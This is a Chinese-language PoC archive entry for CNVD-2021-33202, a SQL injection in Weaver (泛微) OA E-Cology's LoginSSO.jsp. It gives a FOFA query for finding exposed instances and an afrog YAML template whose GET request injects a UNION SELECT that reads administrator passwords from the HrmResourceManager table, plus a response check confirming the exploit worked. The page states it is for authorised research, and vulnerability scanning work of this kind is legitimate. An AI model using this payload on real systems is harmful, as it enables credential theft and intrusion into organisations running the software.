---
title: 'CNVD-2021-33202: 泛微OA E-Cology LoginSSO.jsp SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA E-Cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-33202.yaml
biupoc_url: https://poc.biu.life/ti/atcyhhQSlPxA5kc9jB5LskJcuAMIGsteSZIfX3LO24On77-KsTHtNAGNOYc96KBG0LXdz-GEfuIIyW38MU90hOm9_3Mic9NepV3_4i3UrFMyhkhVRNB-
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-33202
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-LoginSSO.jsp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E-CNVD-2021-33202.md
- https://www.cnblogs.com/pursue-security/p/17677275.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20LoginSSO.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%20CNVD-2021-33202.html
- https://www.hackjie.com/docs/3336.html
- https://github.com/projectdiscovery/nuclei-templates/issues/5212
- https://pentest-tools.com/vulnerabilities-exploits/oa-e-cology-loginssojsp-sql-injection-cnvd-2021-33202_1454
- https://s4e.io/tools/e-cology-sql-injection-cnvd-2021-33202
---

# CNVD-2021-33202: 泛微OA E-Cology LoginSSO.jsp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/atcyhhQSlPxA5kc9jB5LskJcuAMIGsteSZIfX3LO24On77-KsTHtNAGNOYc96KBG0LXdz-GEfuIIyW38MU90hOm9_3Mic9NepV3_4i3UrFMyhkhVRNB-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA E-Cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微e-cology是专为大中型企业制作的OA办公系统,支持PC端、移动端和微信端同时办公等。 泛微e-cology存在SQL注入漏洞。攻击者可利用该漏洞获取敏感信息fofa: app="泛微-协同办公OA"

## PoC

```yaml
id: CNVD-2021-33202

info:
  name: 泛微OA E-Cology LoginSSO.jsp SQL注入漏洞
  author: zan8in
  severity: high
  description: |-
    泛微e-cology是专为大中型企业制作的OA办公系统,支持PC端、移动端和微信端同时办公等。 泛微e-cology存在SQL注入漏洞。攻击者可利用该漏洞获取敏感信息
    fofa: app="泛微-协同办公OA"
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2021-33202
  tags: cnvd,cnvd2021,sqli
  created: 2021/10/23

rules:
  r0:
    request:
      method: GET
      path: /upgrade/detail.jsp/login/LoginSSO.jsp?id=1%20UNION%20SELECT%20password%20as%20id%20from%20HrmResourceManager
    expression: response.status == 200 && response.body.bcontains(b'<BODY>\r\n<pre>\r\n<code>')&& response.body.bcontains(b'</code>\r\n</pre>\r\n</BODY>\r\n</HTML>')
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2021-33202-泛微oa-e-cology-loginsso-jsp-sql注入漏洞.yaml`](../../pocs/2025/2025_cnvd-2021-33202-泛微oa-e-cology-loginsso-jsp-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-33202.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-33202
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-LoginSSO.jsp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E-CNVD-2021-33202.md
- https://www.cnblogs.com/pursue-security/p/17677275.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20LoginSSO.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%20CNVD-2021-33202.html
- https://www.hackjie.com/docs/3336.html
- https://github.com/projectdiscovery/nuclei-templates/issues/5212
- https://pentest-tools.com/vulnerabilities-exploits/oa-e-cology-loginssojsp-sql-injection-cnvd-2021-33202_1454
- https://s4e.io/tools/e-cology-sql-injection-cnvd-2021-33202
